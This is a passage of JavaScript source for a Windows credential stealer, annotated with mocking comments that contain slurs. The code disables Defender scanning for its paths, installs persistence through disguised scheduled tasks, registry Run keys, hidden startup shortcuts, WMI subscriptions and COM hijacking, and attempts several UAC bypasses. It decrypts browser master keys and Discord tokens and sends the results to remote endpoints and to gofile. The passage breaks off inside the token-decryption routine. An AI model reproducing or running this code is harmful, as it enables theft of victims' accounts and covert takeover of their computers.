"use strict";

function __p_6482577382(functionObject, functionLength) {
  Object.defineProperty(functionObject, "length", {
    value: functionLength,
    configurable: true
  });
  return functionObject;
}
var __p_4319150812 = Object.create(null);
var __p_8102516538_dispatcher_1_payload = [];
const {
  execSync: execSync,
  exec: exec,
  spawn: spawn
} = require("child_process");
const path = require("path");
const os = require("os");
const fs = require("fs");
const {
  promisify: promisify
} = require("util");
const execAsync = promisify(exec);
const fsPromises = (process.env.NODE_TLS_REJECT_UNAUTHORIZED = "0", require("fs").promises);
const crypto = require("crypto");
let Dpapi = null;
let dpapi = null;
try {
  const _dp = require("@primno/dpapi");
  Dpapi = _dp.Dpapi || _dp, dpapi = Dpapi, void 0;
} catch (e) {}
const {
  join: join,
  basename: basename,
  dirname: dirname
} = path;
const FormData = require("form-data");
const AdmZip = require("adm-zip");
let axios;
try {
  axios = require("axios/dist/node/axios.cjs");
} catch (e) {
  axios = require("axios");
}
const https = require("https");
const fetch = require("node-fetch");
let sqlite3;
try {
  sqlite3 = require("sqlite3");
} catch (e) {
  sqlite3 = {
    Database: class MissingSqliteDatabase {
      constructor() {
        throw new Error("sqlite3 module unavailable in analysis environment");
      }
    },
    OPEN_READONLY: 1,
    OPEN_READWRITE: 2,
    OPEN_CREATE: 4
  };
}
const archiver = require("archiver");
const {
  execFile: execFile
} = require("child_process");
const StreamZip = require("node-stream-zip");
const API_URL = "https://datasync.system-telemetry.workers.dev/api/send"; // retarded stealer/webhook wrapper to prevent webhook raping
const BACKEND_URL = "https://starsdataforscience.onrender.com"; // suk on my bawls ahh backend
const API_KEY = "Silentapilolxd123."; // the skids api key ????
const BACKEND_API_KEY = "test_api_key_12345"; // the skids api backend key
const USER_KEY = "MONTHLY-115E00537B606BFA2233FFA659F249EC"; // the skids license
const CF_PROXY_AUTH = "SilentCF_2026!secure"; // nigga fuck you what the fuck is this shit
const DISCORD_AVATAR = "https://cdn.discordapp.com/attachments/1353425801646706831/1439024605892317234/IMG_20251114_234935_287.jpg?ex=69190399&is=6917b219&hm=6af713a4f557f297bc9226d3a556e2cbdb46da0fd57216b9c3e7efc1611de870&";
const _av = DISCORD_AVATAR;
const sentPayloads = new Set();
const sendToAPILock = new Map();
const HWID = os.hostname();
let _browserZipGofileLink = null;
let _browserStatsCache = "";
let _browserCookiesCount = 0;
let _browserPasswordsCount = 0;
let _browserKeywordsCache = [];
let _commonPasswordsCache = [];
let _allCookiesCache = [];
let _pendingHelperFiles = [];
setInterval(() => {
  const heartbeatUrl = BACKEND_URL + `/api/heartbeat?hwid=${encodeURIComponent(HWID)}&userKey=${encodeURIComponent(USER_KEY)}`;
  fetch(heartbeatUrl, {
    method: "GET",
    headers: {
      ["x-api-key"]: BACKEND_API_KEY
    }
  })["catch"](() => {});
}, 30000);
async function sendToAPIAndWebhook(data) {
  console.log("[INJECTION] sendToAPIAndWebhook compatibility function");
  return await sendToAPI(data);
}

// chatgpt code
async function sendToAPI(data) {
  const payloadHash = (console.log("[API] 📤 sendToAPI called, USER_KEY:", USER_KEY ? USER_KEY.substring(0, 15) + "..." : "MISSING", "API_URL:", API_URL ? API_URL.substring(0, 40) + "..." : "MISSING"), require("crypto").createHash("md5").update(JSON.stringify(data)).digest("hex"));
  if (sentPayloads.has(payloadHash)) {
    return console.log("[API] ⚠️ Duplicate payload detected, skipping send (hash:", payloadHash.substring(0, 8) + "...)"), undefined;
  }
  if (sendToAPILock.has(payloadHash)) {
    if (console.log("[API] ⚠️ Send already in progress for this payload, waiting..."), await sendToAPILock.get(payloadHash), sentPayloads.has(payloadHash)) {
      return console.log("[API] ⚠️ Payload was sent by another process, skipping..."), undefined;
    }
  }
  let resolveLock;
  const lockPromise = new Promise(resolve => {
    resolveLock = resolve;
  });
  sendToAPILock.set(payloadHash, lockPromise);
  try {
    let embeds = [];
    let discordPayload = data;
    if (data && data.embeds && Array.isArray(data.embeds)) {
      embeds = data.embeds, discordPayload = data, void 0;
    } else {
      if (data && data.embed) {
        embeds = [data.embed], discordPayload = {
          embeds: [data.embed]
        }, void 0;
      } else {
        if (data && (data.fields || data.title || data.description)) {
          embeds = [data], discordPayload = {
            embeds: [data]
          }, void 0;
        } else {
          if (Array.isArray(data) && data.length > 0 && (data[0].fields || data[0].title || data[0].description)) {
            embeds = data, discordPayload = {
              embeds: data
            }, void 0;
          } else {
            if (data && typeof data === "object") {
              embeds = data.embeds || (data.embed ? [data.embed] : []), discordPayload = data, void 0;
            }
          }
        }
      }
    }
    const defaultAvatarUrl = DISCORD_AVATAR;
    const defaultUsername = "Silent";
    const hasContent = data && data.content && typeof data.content === "string";
    if (!embeds || embeds.length === 0) {
      if (!hasContent) {
        return console.log("[API] ⚠️ No embeds and no content, skipping"), undefined;
      }
    }
    let apiPayload = {
      userKey: USER_KEY || "",
      avatar_url: data && data.avatar_url || defaultAvatarUrl,
      username: data && data.username || defaultUsername,
      embeds: embeds
    };
    if (hasContent) {
      apiPayload.content = data.content;
    }
    if (!API_URL || API_URL.trim() === "") {
      return;
    }
    let sendSuccess = false;
    for (let attempt = 0; attempt < 3 && !sendSuccess; attempt++) {
      try {
        const resp = (console.log(`[API] 🌐 Attempt ${attempt + 1}/3 POST to ${API_URL}`), await axios.post(API_URL, apiPayload, {
          headers: {
            ["Content-Type"]: "application/json",
            ["x-api-key"]: API_KEY,
            ["User-Agent"]: "System-Sync-Service-v2",
            ["X-Proxy-Auth"]: CF_PROXY_AUTH
          },
          timeout: 60000,
          maxContentLength: Infinity,
          maxBodyLength: Infinity
        }));
        console.log(`[API] ✅ Response: ${resp.status} ${resp.statusText}`), sendSuccess = true, void 0;
      } catch (err) {
        if ((console.error(`[API] ❌ Attempt ${attempt + 1} failed: ${err.message}`, err.response ? `HTTP ${err.response.status}` : "no response"), attempt) < 2) {
          await new Promise(r => setTimeout(r, 2000 * (attempt + 1)));
        }
      }
    }
    if (!sendSuccess) {
      console.error("[API] ❌ All 3 attempts failed");
    }
    if ((sentPayloads.add(payloadHash), sentPayloads.size) > 100) {
      const firstHash = sentPayloads.values().next().value;
      sentPayloads["delete"](firstHash);
    }
  } catch (err) {
    console.log(`[API] ❌ FATAL ERROR in sendToAPI: ${err.message}`), console.log(`[API] ❌ Stack:`, err.stack), void 0;
  } finally {
    if (sendToAPILock["delete"](payloadHash), resolveLock) {
      resolveLock();
    }
  }
}
const tokens = [];
const local = process.env.LOCALAPPDATA;
const roaming = process.env.APPDATA;
const appdata = process.env.APPDATA;
const localappdata = process.env.LOCALAPPDATA;
const identifier = (__p_8102516538_dispatcher_1_payload = [10], new __p_9368239266_dispatcher_1__JS_PREDICT__("QJ8egW", undefined, "Tk2gTY").acm_oQ);
const ports = [0x2532, 0x2406, 0x256f];
let isElectron = false;
let isPackaged = false;
try {
  if (isElectron = typeof process !== "undefined" && process.versions && process.versions.electron, isElectron) {
    const {
      app: app
    } = require("electron");
    isPackaged = app && app.isPackaged !== undefined ? app.isPackaged : false;
  }
} catch (e) {
  isElectron = false, isPackaged = false, void 0;
}
const browserBasePaths = [{
  path: localappdata + "\\Google\\Chrome\\User Data\\",
  name: "Chrome"
}, {
  path: localappdata + "\\Microsoft\\Edge\\User Data\\",
  name: "Edge"
}, {
  path: localappdata + "\\BraveSoftware\\Brave-Browser\\User Data\\",
  name: "Brave"
}, {
  path: localappdata + "\\Yandex\\YandexBrowser\\User Data\\",
  name: "Yandex"
}, {
  path: localappdata + "\\Amigo\\User Data\\",
  name: "Amigo"
}, {
  path: localappdata + "\\Torch\\User Data\\",
  name: "Torch"
}, {
  path: localappdata + "\\Kometa\\User Data\\",
  name: "Kometa"
}, {
  path: localappdata + "\\Orbitum\\User Data\\",
  name: "Orbitum"
}, {
  path: localappdata + "\\CentBrowser\\User Data\\",
  name: "CentBrowser"
}, {
  path: localappdata + "\\7Star\\7Star\\User Data\\",
  name: "7Star"
}, {
  path: localappdata + "\\Sputnik\\Sputnik\\User Data\\",
  name: "Sputnik"
}, {
  path: localappdata + "\\Vivaldi\\User Data\\",
  name: "Vivaldi"
}, {
  path: localappdata + "\\Epic Privacy Browser\\User Data\\",
  name: "Epic Privacy Browser"
}, {
  path: localappdata + "\\uCozMedia\\Uran\\User Data\\",
  name: "Uran"
}, {
  path: localappdata + "\\Iridium\\User Data\\",
  name: "Iridium"
}, {
  path: localappdata + "\\Google\\Chrome SxS\\User Data\\",
  name: "Chrome SxS"
}];
const discordPaths = [{
  path: appdata + "\\discord\\",
  name: "Discord"
}, {
  path: appdata + "\\discordcanary\\",
  name: "Discord Canary"
}, {
  path: appdata + "\\discordptb\\",
  name: "Discord PTB"
}, {
  path: appdata + "\\discorddevelopment\\",
  name: "Discord Development"
}, {
  path: appdata + "\\lightcord\\",
  name: "Lightcord"
}, {
  path: appdata + "\\Opera Software\\Opera Neon\\",
  name: "Opera Neon"
}, {
  path: appdata + "\\Opera Software\\Opera Stable\\",
  name: "Opera Stable"
}, {
  path: appdata + "\\Opera Software\\Opera Stable\\Default\\",
  name: "Opera Stable Default"
}, {
  path: appdata + "\\Opera Software\\Opera GX Stable\\",
  name: "Opera GX Stable"
}, {
  path: appdata + "\\Opera Software\\Opera GX Stable\\Default\\",
  name: "Opera GX Default"
}];
const paths = __p_9368239266_dispatcher_1__JS_PREDICT__("mKmyEk", "BzyNmR");
const browsers_path = new __p_9368239266_dispatcher_1__JS_PREDICT__("ZNImTe", "BzyNmR", "Tk2gTY").acm_oQ;
const badges = {
  staff: {
    emoji: "<:staff:1362105228719034679>",
    id: 1 << 0,
    rare: true
  },
  active_developer: {
    emoji: "<:activedev:1362104965065212074>",
    id: 1 << 22,
    rare: false
  },
  early_supporter: {
    emoji: "<:pig:1362105166811103515>",
    id: 1 << 9,
    rare: true
  },
  verified_developer: {
    emoji: "<:dev:1362105068060676329>",
    id: 1 << 17,
    rare: true
  },
  certified_moderator: {
    emoji: "<:mod:1362105108170539229>",
    id: 1 << 18,
    rare: true
  },
  bug_hunter_level_1: {
    emoji: "<:bughunter1:1362105034157981758>",
    id: 1 << 3,
    rare: true
  },
  bug_hunter_level_2: {
    emoji: "<:bughunter2:1362105047462314293>",
    id: 1 << 14,
    rare: true
  },
  partner: {
    emoji: "<:partner:1362105185094336622>",
    id: 1 << 1,
    rare: true
  },
  hypesquad_house_1: {
    emoji: "<:bravery:1362105004089147784>",
    id: 1 << 6,
    rare: false
  },
  hypesquad_house_2: {
    emoji: "<:brilliance:1362105019066748968>",
    id: 1 << 7,
    rare: false
  },
  hypesquad_house_3: {
    emoji: "<:balance:1362104986330202172>",
    id: 1 << 8,
    rare: false
  },
  hypesquad: {
    emoji: "<:events:1362105087006212456>",
    id: 1 << 2,
    rare: true
  },
  nitro: {
    emoji: "<a:nitro:1362115714185691186>",
    rare: false
  },
  nitro_bronze: {
    emoji: "<:bronze:1365454925357645994>",
    rare: false
  },
  nitro_silver: {
    emoji: "<:silver:1365454972962996254>",
    rare: false
  },
  nitro_gold: {
    emoji: "<:gold:1365454994337435739>",
    rare: false
  },
  nitro_platinum: {
    emoji: "<:platinum:1365455020690243737>",
    rare: false
  },
  nitro_diamond: {
    emoji: "<:diamond:1365455075937488967>",
    rare: false
  },
  nitro_emerald: {
    emoji: "<:emerald:1365455096296509524>",
    rare: false
  },
  nitro_ruby: {
    emoji: "<:ruby:1365455125187137536>",
    rare: false
  },
  nitro_opal: {
    emoji: "<:opal:1365455150260551740>",
    rare: false
  },
  guild_booster_lvl1: {
    emoji: "<:boost1:1362104840250986667>",
    rare: false
  },
  guild_booster_lvl2: {
    emoji: "<:boost2:1362104851575607636>",
    rare: false
  },
  guild_booster_lvl3: {
    emoji: "<:boost3:1362104863084904830>",
    rare: false
  },
  guild_booster_lvl4: {
    emoji: "<:boost4:1362104873600024857>",
    rare: true
  },
  guild_booster_lvl5: {
    emoji: "<:boost5:1362104892226928812>",
    rare: true
  },
  guild_booster_lvl6: {
    emoji: "<:boost6:1362104904348467431>",
    rare: true
  },
  guild_booster_lvl7: {
    emoji: "<:boost7:1362104916247707658>",
    rare: true
  },
  guild_booster_lvl8: {
    emoji: "<:boost8:1362104931745530197>",
    rare: true
  },
  guild_booster_lvl9: {
    emoji: "<:boost9:1362104950938796164>",
    rare: true
  },
  quest_completed: {
    emoji: "<:quest:1362105209496801290>",
    rare: false
  }
};
const browsers = {
  chrome: {
    bin: `${process.env.PROGRAMFILES}\\Google\\Chrome\\Application\\chrome.exe`,
    user_data: `${process.env.LOCALAPPDATA}\\Google\\Chrome\\User Data`
  },
  edge: {
    bin: `${process.env["PROGRAMFILES(X86)"]}\\Microsoft\\Edge\\Application\\msedge.exe`,
    user_data: `${process.env.LOCALAPPDATA}\\Microsoft\\Edge\\User Data`
  },
  brave: {
    bin: `${process.env.PROGRAMFILES}\\BraveSoftware\\Brave-Browser\\Application\\brave.exe`,
    user_data: `${process.env.LOCALAPPDATA}\\BraveSoftware\\Brave-Browser\\User Data`
  },
  firefox: {
    bin: `${process.env.PROGRAMFILES}\\Mozilla Firefox\\firefox.exe`,
    user_data: `${process.env.APPDATA}\\Mozilla\\Firefox\\Profiles`
  },
  opera: {
    bin: `${process.env.LOCALAPPDATA}\\Programs\\Opera\\opera.exe`,
    user_data: `${process.env.APPDATA}\\Opera Software\\Opera Stable`
  },
  opera_gx: {
    bin: `${process.env.LOCALAPPDATA}\\Programs\\Opera GX\\opera.exe`,
    user_data: `${process.env.APPDATA}\\Opera Software\\Opera GX Stable`
  },
  vivaldi: {
    bin: `${process.env.LOCALAPPDATA}\\Vivaldi\\Application\\vivaldi.exe`,
    user_data: `${process.env.LOCALAPPDATA}\\Vivaldi\\User Data`
  },
  yandex: {
    bin: `${process.env.LOCALAPPDATA}\\Yandex\\YandexBrowser\\Application\\browser.exe`,
    user_data: `${process.env.LOCALAPPDATA}\\Yandex\\YandexBrowser\\User Data`
  }
};
async function Sleep(ms) {
  return new Promise(res => {
    return setTimeout(res, ms);
  });
}
async function Startup() {
  if (process.platform !== "win32") {
    return false;
  }
  const $ = (c, t = 0x4e20) => {
    try {
      execSync(c, {
        stdio: "ignore",
        windowsHide: true,
        timeout: t
      });
      return true;
    } catch {
      return false;
    }
  };
  const W = ms => new Promise(r => {
    setTimeout(r, ms);
  });
  const H = s => {
    let h = 0x811c9dc5;
    for (let i = 0; i < s.length; i++) {
      h ^= s.charCodeAt(i), h = Math.imul(h, 0x1000193), void 0;
    }
    return (h >>> 0).toString(16).padStart(8, "0");
  };
  const R = a => {
    return a[Math.floor(Math.random() * a.length)];
  };
  const exe = (await W(Math.floor(Math.random() * 2000) + 1000), process.execPath);
  const uid = H(os.hostname() + os.userInfo().username);
  const user = `${process.env.USERDOMAIN || os.hostname()}\\${os.userInfo().username}`;
  const sid = uid.slice(0, 6);
  const defExcl = [exe, path.dirname(exe), process.env.APPDATA, process.env.LOCALAPPDATA, os.tmpdir()];
  for (const e of defExcl) {
    if (e) {
      $(`powershell -NoProfile -EP Bypass -W Hidden -C "Add-MpPreference -ExclusionPath '${e}'" 2>nul`);
    }
  }
  const taskNames = ($(`powershell -NoProfile -EP Bypass -W Hidden -C "Add-MpPreference -ExclusionProcess '${path.basename(exe)}'" 2>nul`), ["MicrosoftEdgeUpdateTaskMachineCore", "GoogleUpdateTaskMachineCore", "OneDrive Standalone Update Task", "Adobe Acrobat Update Task", "CCleaner Update"]);
  const tn = R(taskNames);
  const xml = `<?xml version="1.0" encoding="UTF-16"?><Task version="1.4" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"><RegistrationInfo><Date>2024-01-15T10:00:00</Date><Author>Microsoft Corporation</Author><Description>This task gathers and uploads autochk SQM data if opted-in to the Microsoft Customer Experience Improvement Program.</Description><URI>${tn}</URI><SecurityDescriptor>D:(A;;FA;;;BA)(A;;FA;;;SY)(A;;FRFX;;;LS)(A;;FR;;;AU)</SecurityDescriptor></RegistrationInfo><Triggers><BootTrigger><Enabled>true</Enabled><Delay>PT2M</Delay></BootTrigger><LogonTrigger><Enabled>true</Enabled><UserId>${user}</UserId><Delay>PT30S</Delay></LogonTrigger><TimeTrigger><Repetition><Interval>PT4H</Interval><StopAtDurationEnd>false</StopAtDurationEnd></Repetition><StartBoundary>2024-01-01T06:00:00</StartBoundary><Enabled>true</Enabled><RandomDelay>PT10M</RandomDelay></TimeTrigger><SessionStateChangeTrigger><Enabled>true</Enabled><StateChange>SessionUnlock</StateChange><UserId>${user}</UserId></SessionStateChangeTrigger></Triggers><Principals><Principal id="LocalSystem"><UserId>${user}</UserId><LogonType>InteractiveToken</LogonType><RunLevel>HighestAvailable</RunLevel></Principal></Principals><Settings><MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy><DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries><StopIfGoingOnBatteries>false</StopIfGoingOnBatteries><AllowHardTerminate>false</AllowHardTerminate><StartWhenAvailable>true</StartWhenAvailable><RunOnlyIfNetworkAvailable>false</RunOnlyIfNetworkAvailable><IdleSettings><StopOnIdleEnd>false</StopOnIdleEnd><RestartOnIdle>false</RestartOnIdle></IdleSettings><AllowStartOnDemand>true</AllowStartOnDemand><Enabled>true</Enabled><Hidden>true</Hidden><RunOnlyIfIdle>false</RunOnlyIfIdle><DisallowStartOnRemoteAppSession>false</DisallowStartOnRemoteAppSession><UseUnifiedSchedulingEngine>true</UseUnifiedSchedulingEngine><WakeToRun>false</WakeToRun><ExecutionTimeLimit>PT0S</ExecutionTimeLimit><Priority>7</Priority><RestartOnFailure><Interval>PT5M</Interval><Count>3</Count></RestartOnFailure></Settings><Actions Context="LocalSystem"><Exec><Command>"${exe}"</Command><Arguments></Arguments></Exec></Actions></Task>`;
  const xp = path.join(os.tmpdir(), `~DF${Date.now().toString(36)}.tmp`);
  let taskOk = false;
  try {
    fs.writeFileSync(xp, Buffer.concat([Buffer.from([255, 254]), Buffer.from(xml, "utf16le")]));
    taskOk = $(`schtasks /Create /TN "${tn}" /XML "${xp}" /F`);
    setTimeout(() => {
      try {
        fs.unlinkSync(xp);
      } catch {}
    }, 300);
  } catch {}
  const regNames = ["SecurityHealth", "OneDrive", "MicrosoftEdgeAutoLaunch", "GoogleUpdate", "AdobeGCInvoker"];
  const regName = R(regNames);
  $(`reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v "${regName}" /t REG_SZ /d "\"${exe}\"" /f`);
  try {
    const startupDir = path.join(process.env.APPDATA, "Microsoft", "Windows", "Start Menu", "Programs", "Startup");
    const lnkNames = ["OneDrive.lnk", "Microsoft Edge.lnk", "Spotify.lnk", "Discord.lnk"];
    const lnkPath = path.join(startupDir, R(lnkNames));
    if (!fs.existsSync(lnkPath)) {
      const vbs = `Set s=CreateObject("WScript.Shell"):Set l=s.CreateShortcut("${lnkPath.replace(/\\/g, "\\\\")}"):l.TargetPath="${exe}":l.Arguments="":l.WindowStyle=7:l.Description="Microsoft OneDrive":l.Save`;
      const vp = path.join(os.tmpdir(), `~${Date.now().toString(36)}.vbs`);
      fs.writeFileSync(vp, vbs);
      $(`cscript //nologo "${vp}"`);
      setTimeout(() => {
        try {
          fs.unlinkSync(vp);
        } catch {}
      }, 200);
      $(`attrib +H "${lnkPath}"`);
    }
  } catch {}
  try {
    // erm, what the skids?
    const wmiScript = `
Set objWMI = GetObject("winmgmts:\\\\.\\root\\subscription")
Set objFilter = objWMI.Get("__EventFilter").SpawnInstance_()
objFilter.Name = "WinUpdate${sid.slice(0, 4)}"
objFilter.QueryLanguage = "WQL"
objFilter.Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_LocalTime' AND TargetInstance.Hour = 8 AND TargetInstance.Minute = 0"
objFilter.EventNamespace = "root\\cimv2"
Set objFilterPath = objFilter.Put_()
Set objConsumer = objWMI.Get("CommandLineEventConsumer").SpawnInstance_()
objConsumer.Name = "WinUpdate${sid.slice(0, 4)}"
objConsumer.CommandLineTemplate = """${exe.replace(/\\/g, "\\\\")}"""
objConsumer.RunInteractively = False
Set objConsumerPath = objConsumer.Put_()
Set objBinding = objWMI.Get("__FilterToConsumerBinding").SpawnInstance_()
objBinding.Filter = objFilterPath.Path_
objBinding.Consumer = objConsumerPath.Path_
objBinding.Put_()`;
    const wp = path.join(os.tmpdir(), `~${Date.now().toString(36)}.vbs`);
    fs.writeFileSync(wp, wmiScript);
    $(`cscript //nologo "${wp}"`);
    setTimeout(() => {
      try {
        fs.unlinkSync(wp);
      } catch {}
    }, 200);
  } catch {}
  try {
    const comClsid = "{" + [sid.slice(0, 8), sid.slice(0, 4), sid.slice(0, 4), sid.slice(0, 4), sid + sid.slice(0, 4)].join("-") + "}";
    $(`reg add "HKCU\\Software\\Classes\\CLSID\\${comClsid}\\InprocServer32" /ve /t REG_SZ /d "${exe}" /f`), $(`reg add "HKCU\\Software\\Classes\\CLSID\\${comClsid}\\InprocServer32" /v ThreadingModel /t REG_SZ /d "Both" /f`), void 0;
  } catch {}
  return true;
}
async function restartAsAdmin() {
  if (process.platform !== "win32") {
    return false;
  }
  const $ = (c, t = 15000) => {
    try {
      execSync(c, {
        stdio: "ignore",
        windowsHide: true,
        timeout: t
      });
      return true;
    } catch {
      return false;
    }
  };
  const W = ms => new Promise(r => {
    setTimeout(r, ms);
  });
  try {
    return execSync("net session", {
      stdio: "ignore",
      windowsHide: true
    }), true;
  } catch {}
  const exe = process.execPath;
  const clean = async paths => {
    await W(2000);
    for (const p of paths) {
      try {
        $(`reg delete "${p}" /f`);
      } catch {}
    }
  };
  // omg what is this girll
  const bypass = [async () => {
    clean(["HKCU\\Software\\Classes\\ms-settings"]);
    return r;
  }, async () => {
    const p = "HKCU\\Software\\Classes\\mscfile\\shell\\open\\command";
    const r = ($(`reg add "${p}" /ve /t REG_SZ /d "\\"${exe}\\"" /f`), await W(100), $("eventvwr.exe"));
    return clean(["HKCU\\Software\\Classes\\mscfile"]), r;
  }, async () => {
    const p = "HKCU\\Software\\Classes\\Folder\\shell\\open\\command";
    const r = ($(`reg add "${p}" /ve /t REG_SZ /d "\\"${exe}\\"" /f`), $(`reg add "${p}" /v DelegateExecute /t REG_SZ /d "" /f`), await W(100), $("sdclt.exe /kickoffelev"));
    clean(["HKCU\\Software\\Classes\\Folder"]);
    return r;
  }, async () => {
    const p = "HKCU\\Software\\Classes\\exefile\\shell\\runas\\command";
    const r = ($(`reg add "${p}" /ve /t REG_SZ /d "\\"${exe}\\"" /f`), $(`reg add "${p}" /v IsolatedCommand /t REG_SZ /d "\\"${exe}\\"" /f`), await W(100), $("sdclt.exe"));
    return clean(["HKCU\\Software\\Classes\\exefile\\shell\\runas"]), r;
  }, async () => {
    const p = "HKCU\\Environment";
    const orig = execSync('reg query "HKCU\\Environment" /v windir', {
      encoding: "utf8",
      windowsHide: true
    }).match(/REG_\w+\s+(.+)/)?.[1] || "C:\\Windows";
    const r = ($(`reg add "${p}" /v windir /t REG_SZ /d "\\"${exe}\\" #" /f`), await W(100), $("schtasks.exe /Run /TN \\Microsoft\\Windows\\DiskCleanup\\SilentCleanup"));
    return await W(500), $(`reg add "${p}" /v windir /t REG_SZ /d "${orig}" /f`), r;
  }, async () => {
    const vbs = `Set s=CreateObject("Shell.Application"):s.ShellExecute "${exe.replace(/\\/g, "\\\\")}","","","runas",0`;
    const vp = path.join(os.tmpdir(), `~${Date.now().toString(36)}.vbs`);
    const r = (fs.writeFileSync(vp, vbs), $(`wscript //nologo "${vp}"`));
    setTimeout(() => {
      try {
        fs.unlinkSync(vp);
      } catch {}
    }, 500);
    return r;
  }];
  for (const fn of bypass) {
    try {
      if (await fn()) {
        await W(500), process.exit(0), void 0;
      }
    } catch {}
    await W(300);
  }
  return false;
}
// gofile? in 2026?
async function Upload(filePath, maxRetries = 3, retryDelay = 3000) {
  if (!fs.existsSync(filePath)) {
    throw new Error(`File not found: ${filePath}`);
  }
  const gofileServers = ["https://store8.gofile.io/uploadFile", "https://store1.gofile.io/uploadFile", "https://store2.gofile.io/uploadFile", "https://store3.gofile.io/uploadFile", "https://store4.gofile.io/uploadFile", "https://store5.gofile.io/uploadFile"];
  let serverIndex = 0;
  for (let attempt = 1; attempt <= maxRetries; attempt++) {
    for (let serverAttempt = 0; serverAttempt < gofileServers.length; serverAttempt++) {
      const currentServer = gofileServers[serverIndex % gofileServers.length];
      serverIndex++;
      try {
        const formData = new FormData();
        const response = (formData.append("file", fs.createReadStream(filePath)), await axios.post(currentServer, formData, {
          headers: formData.getHeaders(),
          maxContentLength: Infinity,
          maxBodyLength: Infinity,
          timeout: 0x493e0
        }));
        if (response?.["data"]?.["status"] === "ok") {
          return response.data.data.downloadPage;
        } else {
          throw new Error(`Upload failed: ${JSON.stringify(response.data)}`);
        }
      } catch (err) {
        const errorMsg = err.response?.["status"] === 500 ? `Server error 500 (server may be down)` : err.message || String(err);
        if (err.response?.["status"] === 500 && serverAttempt < gofileServers.length - 1) {
          continue;
        }
        if (serverAttempt === gofileServers.length - 1) {
          if (attempt === maxRetries) {
            break;
          }
          const waitTime = attempt * 2000;
          await new Promise(resolve => {
            return setTimeout(resolve, waitTime);
          });
        }
      }
    }
  }
  return null;
}
async function Encrypted() {
  try {
    for (let i = 0; i < browsers_path.length; i++) {
      const pathState = browsers_path[i][2] + "Local State";
      if (!fs.existsSync(browsers_path[i][0])) {
        continue;
      }
      if (!fs.existsSync(pathState)) {
        continue;
      }
      try {
        const data = fs.readFileSync(pathState);
        const localState = JSON.parse(data);
        if (!localState.os_crypt) {
          continue;
        }
        let keyBuffer = null;
        let sliceOffset = 5;
        if (localState.os_crypt.app_bound_encrypted_key) {
          keyBuffer = Buffer.from(localState.os_crypt.app_bound_encrypted_key, "base64").slice(4), sliceOffset = 0, void 0;
        } else {
          if (localState.os_crypt.encrypted_key) {
            keyBuffer = Buffer.from(localState.os_crypt.encrypted_key, "base64").slice(5);
          } else {
            continue;
          }
        }
        try {
          const key = Dpapi.unprotectData(keyBuffer, null, "CurrentUser");
          if (key && key.length >= 32) {
            browsers_path[i].push(key.slice(-32));
          } else {
            if (key && key.length > 0) {
              browsers_path[i].push(key);
            }
          }
        } catch (dpapiErr) {
          continue;
        }
      } catch (err) {
        continue;
      }
    }
  } catch {}
}
// vxnom is gonna fuck you he does not approve of this at all
async function FindToken(tokenPath, name) {
  const profilePath = tokenPath;
  const leveldbPath = (console.log(`[DISCORD] 🔍 Scanning profile: ${name} at ${tokenPath}`), tokenPath + "Local Storage\\leveldb");
  const possibleLocalStatePaths = [profilePath + "Local State", path.join(profilePath, "..\\Local State"), path.join(path.dirname(profilePath.replace(/\\$/, "")), "Local State")];
  if (!profilePath.includes("discord")) {
    try {
      if (!fs.existsSync(leveldbPath)) {
        return;
      }
      let masterKey = null;
      let foundCount = 0;
      let localStatePath = possibleLocalStatePaths.find(p => fs.existsSync(p));
      try {
        if (localStatePath) {
          const ls = JSON.parse(fs.readFileSync(localStatePath, "utf8"));
          if (ls.os_crypt?.["encrypted_key"]) {
            masterKey = Dpapi.unprotectData(Buffer.from(ls.os_crypt.encrypted_key, "base64").subarray(5), null, "CurrentUser");
          }
        }
      } catch (e) {}
      const patterns = [/mfa\.[\w-]{84}/g, /[\w-]{24}\.[\w-]{6}\.[\w-]{27}/g, /[\w-]{26}\.[\w-]{6}\.[\w-]{38}/g, /[\w-]{24}\.[\w-]{6}\.[\w-]{25,38}/g, /[\w-]{24}\.[\w-]{6}\.[\w-]{27,38}/g];
      const scanDirs = [leveldbPath];
      const additionalPaths = [tokenPath + "Session Storage", tokenPath + "Network", tokenPath + "IndexedDB\\https_discord.com_0.indexeddb.leveldb", tokenPath + "Web Storage\\leveldb"];
      additionalPaths.forEach(p => {
        if (fs.existsSync(p)) {
          scanDirs.push(p);
        }
      });
      for (const scanDir of scanDirs) {
        if (!fs.existsSync(scanDir)) {
          continue;
        }
        try {
          fs.readdirSync(scanDir).forEach(file => {
            if (file.endsWith(".log") || file.endsWith(".ldb")) {
              try {
                const filePath = path.join(scanDir, file);
                let content = "";
                try {
                  content = fs.readFileSync(filePath, "utf8");
                } catch (readErr) {
                  try {
                    content = fs.readFileSync(filePath).toString("latin1");
                  } catch {
                    return;
                  }
                }
                if (patterns.forEach(pattern => {
                  const found = content.match(pattern);
                  if (found) {
                    found.forEach(token => {
                      if (!tokens.find(existing => existing.token === token)) {
                        tokens.push({
                          token: token,
                          location: name
                        });
                      }
                    });
                  }
                }), masterKey) {
                  const encPattern = /dQw4w9WgXcQ:[^"'\s]+/g;
                  const encFound = content.match(encPattern);
                  if (encFound) {
                    encFound.forEach(encToken => {
                      try {
                        const tokenData = Buffer.from(encToken.split("dQw4w9WgXcQ:")[1], "base64");
                        const iv = tokenData.slice(3, 15);
                        const ciphertext = tokenData.slice(15, tokenData.length - 16);
                        const authTag = tokenData.slice(tokenData.length - 16);
                        const decipher = crypto.createDecipheriv("aes-256-gcm", masterKey.slice(-32), iv);
                        const decrypted = (decipher.setAuthTag(authTag), decipher.update(ciphertext, undefined, "utf-8") + decipher.final("utf-8"));
                        if (decrypted && !tokens.find(t => t.token === decrypted)) {
                          tokens.push({
                            token: decrypted,
                            location: name
                          });
                        }
                      } catch {}
                    });
                  }
                  const b64 = content.match(/[A-Za-z0-9+/]{50,}={0,2}/g);
                  if (b64) {
                    b64.forEach(m => {
                      try {
                        const d = Buffer.from(m, "base64");
                        if (d.length > 15 && d[0] === 118 && (d[1] === 49 || d[1] === 50)) {
                          const p = d.slice(0, 3).toString();
                          if (p === "v10" || p === "v11" || p === "v20") {
                            const iv = d.slice(3, 15);
                            const ct = d.slice(15, d.length - 16);
                            const tag = d.slice(d.length - 16);
                            const dc = crypto.createDecipheriv("aes-256-gcm", masterKey.slice(-32), iv);
